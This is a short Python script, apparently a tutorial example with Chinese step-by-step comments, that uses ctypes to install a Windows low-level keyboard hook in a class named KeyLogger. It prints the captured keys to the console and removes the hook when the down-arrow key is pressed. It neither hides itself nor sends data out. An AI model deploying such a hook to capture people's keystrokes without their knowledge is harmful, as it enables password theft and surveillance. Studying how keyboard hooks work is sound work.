# -*- coding: UTF-8 -*-
import sys
import time
from ctypes import *
from ctypes.wintypes import MSG
from ctypes.wintypes import DWORD

user32 = windll.user32      # （1）使用windll声明user32与kernel32类型的变量
kernel32 = windll.kernel32


WH_KEYBOARD_LL = 13  # （2）变量声明
WM_KEYDOWN = 0x100
WM_KEYUP = 0x101
CTRL_CODE = 162


class KeyLogger:  # （3）定义类实现挂钩，拆钩功能。
    def __init__(self):
        self.lUser32 = user32
        self.hooked = None
        self.count = 0

    def installHookProc(self, pointer):  # （4）定义挂钩函数
        self.hooked = self.lUser32.SetWindowsHookExA(
            WH_KEYBOARD_LL,
            pointer,
            None,
            0
        )
        if not self.hooked:
            return False
        return True

    def uninstallHookProc(self):  # （5）定义拆钩函数
        if self.hooked is None:
            return
        self.lUser32.UnhookWindowsHookEx(self.hooked)
        self.hooked = None


def getFPTR(fn):  # （6）获取函数指针
    CMPFUNC = CFUNCTYPE(c_int, c_int, c_int, POINTER(c_void_p))
    return CMPFUNC(fn)


def hookProc(nCode, wParam, lParam):  # （7）定义钩子过程
    if wParam == WM_KEYDOWN:
        return user32.CallNextHookEx(keyLogger.hooked, nCode, wParam, lParam)
    hookedKey = chr(0xFFFFFFFF & lParam[0])
    keycode = 0xFFFFFFFF & lParam[0]
    print(hookedKey, keycode, 'wParam',wParam)
    if (40 == int(keycode)):
        print("down pressed, call uninstallHook()")
        keyLogger.uninstallHookProc()
        sys.exit(0)
    return user32.CallNextHookEx(keyLogger.hooked, nCode, wParam, lParam)


def startKeyLog():  # （8）传递消息
    msg = MSG()
    user32.GetMessageA(byref(msg), 0, 0, 0)


keyLogger = KeyLogger()  # （9）启动消息钩取
print('get pointe func')
pointer = getFPTR(hookProc)

if keyLogger.installHookProc(pointer):
    print("installed keyLogger")
    startKeyLog()
else:
    print('fail')
